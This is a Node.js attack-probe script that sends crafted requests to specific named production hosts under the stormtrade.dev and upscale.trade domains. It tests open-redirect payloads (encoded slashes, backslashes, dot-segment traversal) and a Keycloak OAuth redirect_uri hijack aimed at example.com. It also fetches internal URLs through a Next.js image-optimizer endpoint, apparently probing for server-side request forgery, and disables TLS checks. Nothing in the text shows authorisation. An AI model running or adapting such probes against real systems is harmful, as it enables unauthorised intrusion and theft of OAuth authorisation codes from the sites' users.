const https=require('https');
const t=[
 ['dokploy.stormtrade.dev','//example.com','dok_norm'],
 ['dokploy.stormtrade.dev','/%2f%2fexample.com','dok_pct'],
 ['dokploy.stormtrade.dev','/\\example.com','dok_bs'],
 ['dokploy.stormtrade.dev','/..//example.com','dok_dot'],
 ['dokploy.stormtrade.dev','/%5c%5cexample.com','dok_pctbs'],
 ['www.upscale.trade','/%2f%2fexample.com','www_pct'],
 ['www.upscale.trade','/\\example.com','www_bs'],
 ['www.upscale.trade','/..//example.com','www_dot'],
 ['docs.upscale.trade','/%2f%2fexample.com','docs_pct'],
 ['docs.upscale.trade','/..//example.com','docs_dot'],
 ['app.upscale.trade','/..//example.com','app_dot'],
 ['api.upscale.trade','//example.com','api_norm'],
 ['auth.stormtrade.dev','/auth/realms/storm/protocol/openid-connect/auth?client_id=pmm&redirect_uri=https%3A%2F%2Fpmm.storm.tg%2Fgraph%2Flogin%2Fgeneric_oauth%3Fx%3Dhttps%3A%2F%2Fexample.com&response_type=code&scope=openid','kc_redir_q'],
 ['auth.stormtrade.dev','/auth/realms/storm/protocol/openid-connect/auth?client_id=pmm&redirect_uri=https%3A%2F%2Fpmm.storm.tg%2Fgraph%2Flogin%2Fgeneric_oauth%2F..%2F..%2F..%2F%2Fexample.com&response_type=code&scope=openid','kc_redir_dot']
];
function req(host,path){return new Promise(res=>{const o={hostname:host,port:443,path:path,method:'GET',headers:{'user-agent':'Mozilla/5.0','accept':'*/*'},rejectUnauthorized:false,timeout:15000};const r=https.request(o,x=>{let b='';x.on('data',d=>b+=d);x.on('end',()=>res({s:x.statusCode,loc:x.headers.location||'-',len:b.length,body:b.slice(0,90)}));});r.on('error',e=>res({s:'ERR',loc:String(e).slice(0,70),len:0,body:''}));r.on('timeout',()=>{r.destroy();res({s:'TO',loc:'-',len:0,body:''})});r.end();});}
function opt(url){const p='/_next/image;.png?url='+encodeURIComponent(url)+'&w=64&q=75';return req('upscale.trade',p);}
(async()=>{
 for(const [h,p,tag] of t){const r=await req(h,p);console.log('PROBE',tag,h,p,'S',r.s,'LOC',r.loc,'LEN',r.len,'B',r.body.replace(/\n/g,' '));await new Promise(z=>setTimeout(z,2500));}
 const opts=['https://www.upscale.trade/','https://dokploy.stormtrade.dev/','https://api.upscale.trade/favicon.ico','https://app.upscale.trade/favicon.ico'];
 for(const u of opts){const r=await opt(u);console.log('OPTI',u,'S',r.s,'LEN',r.len,'B',r.body.replace(/\n/g,' '));await new Promise(z=>setTimeout(z,2500));}
})();
